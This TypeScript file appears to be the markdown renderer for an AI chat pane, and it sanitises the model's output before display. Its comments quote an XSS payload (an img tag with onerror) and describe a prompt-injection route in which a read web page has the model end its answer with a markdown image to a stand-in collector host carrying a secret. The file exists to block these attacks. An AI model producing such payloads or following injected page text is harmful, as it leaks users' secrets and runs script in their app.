import hljs from 'highlight.js/lib/common';
import { Marked, type Tokens } from 'marked';
import { pasteBlock, type TextDirection } from '../../shared/chat/chat-paste';

// What Claude writes, as HTML the chat pane can put on screen. Everything that arrives here is text a
// model produced from files, web pages and tool output nobody has read, so the HTML it is allowed to
// carry is decided here and nowhere else: raw HTML in the text is shown as text, a link keeps only an
// address that opens in the browser, and an image only one carried inline.
//
// What getting it wrong looks like: a README Claude quotes holds `<img src=x onerror=...>`, and the
// script runs inside the window that owns every shell.

const LINK_PROTOCOLS = ['http:', 'https:', 'mailto:'];

export function escapeHtml(text: string): string {
  return text.replace(/[&<>"']/g, (character) => `&#${character.charCodeAt(0)};`);
}

// Only an absolute address with a protocol on the list. A relative one names a file in the project,
// and the window would read it as a path inside the app's own bundle.
export function safeLink(href: string): string | null {
  try {
    return LINK_PROTOCOLS.includes(new URL(href).protocol) ? href : null;
  } catch {
    return null;
  }
}

// Only an image carried inline. One from the web is fetched the moment it is drawn, so a page Claude
// read could have it end an answer with `![](https://collector.example/?d=<a secret>)` and the screen
// would send the secret out with no tool call asked about. One on the disk is a way to ask the window
// whether a file exists. Either is shown as a link instead, which opens only on a click.
export function safeImage(href: string): string | null {
  return /^data:image\/(png|jpeg|gif|webp);base64,[A-Za-z0-9+/=]+$/.test(href) ? href : null;
}

export function highlightCode(code: string, language: string | undefined): string {
  const known = language && hljs.getLanguage(language) ? language : null;
  // ponytail: no guessing at an unlabelled block — highlightAuto runs every grammar over it, which
  // costs more than a long answer is worth. Add it when unlabelled blocks turn out to be common.
  return known ? hljs.highlight(code, { language: known }).value : escapeHtml(code);
}

const marked = new Marked({
  gfm: true,
  renderer: {
    html: ({ text }: Tokens.HTML | Tokens.Tag) => escapeHtml(text),
    code: ({ text, lang }: Tokens.Code) => {
      // A paste block is a box of drawn markdown, its source kept for its copy buttons (chat-decision-20).
      const paste = pasteBlock(lang);
      if (paste !== null) {
        const { label, direction } = paste;
        return `<div class="chat-paste" data-source="${escapeHtml(text)}"><div class="chat-paste-head">`
          + `<span class="chat-paste-label">${escapeHtml(label)}</span></div>`
          + `<div class="chat-paste-body" dir="${direction}">${renderMarkdown(text, {}, direction)}</div></div>`;
      }
      const language = lang?.split(/\s/)[0];
      return `<pre class="chat-code"><code class="hljs">${highlightCode(text, language)}</code></pre>`;
    },
    link({ href, title, tokens }: Tokens.Link) {
      const inner = this.parser.parseInline(tokens);
      const safe = safeLink(href);
      if (!safe) return inner;
      return `<a href="${escapeHtml(safe)}"${title ? ` title="${escapeHtml(title)}"` : ''}>${inner}</a>`;
    },
    image({ href, text }: Tokens.Image) {
      const safe = safeImage(href);
      if (safe) return `<img src="${escapeHtml(safe)}" alt="${escapeHtml(text)}">`;
      const link = safeLink(href);
      return link ? `<a href="${escapeHtml(link)}">${escapeHtml(text || link)}</a>` : escapeHtml(text);
    },
  },
});

// The opening tag of a block of prose, at the start of one top-level block's HTML. Only the outermost
// block is given a direction, and what it holds inherits it: `dir="auto"` skips a child that names
// its own, so a list whose items, or a loose list's paragraphs, each did had no letter left to go by,
// laid out left to right with every bullet past the right edge.
const PROSE_BLOCK = /^<(p|h[1-6]|ul|ol|blockquote|table)(?=[\s>])/;

// Each top-level block of prose given a direction. `auto` lays a paragraph out by its first strong
// letter, so one in Persian reads right to left with its punctuation on the left, without any fence;
// an rtl paste box gives `rtl` to each top-level block, which a paragraph opening on a Latin word
// needs, and what that block holds inherits it (chat-decision-21). The box itself is a `div`, so
// its own blocks keep the direction it gave them.
function directed(html: string, direction: TextDirection): string {
  return html.replace(PROSE_BLOCK, `<$1 dir="${direction}"`);
}

// `images` carries an image a doc points at by address, as a data URL, so the text is drawn as written
// and only an image marked reads as one is swapped, never a code sample of one.
export function renderMarkdown(
  text: string, images: Readonly<Record<string, string>> = {}, direction: TextDirection = 'auto',
): string {
  const tokens = marked.lexer(text);
  marked.walkTokens(tokens, (token) => {
    if (token.type === 'image' && Object.hasOwn(images, token.href)) token.href = images[token.href];
  });
  return tokens.map((token) => directed(marked.parser([token]), direction)).join('');
}

// A click on a link in rendered markdown opens it in the browser, never in the window.
export function openLinksOutside(element: HTMLElement, openLink: (url: string) => void): void {
  element.addEventListener('click', (event) => {
    const link = event.target instanceof Element ? event.target.closest('a') : null;
    if (link === null) return;
    event.preventDefault();
    openLink(link.href);
  });
}
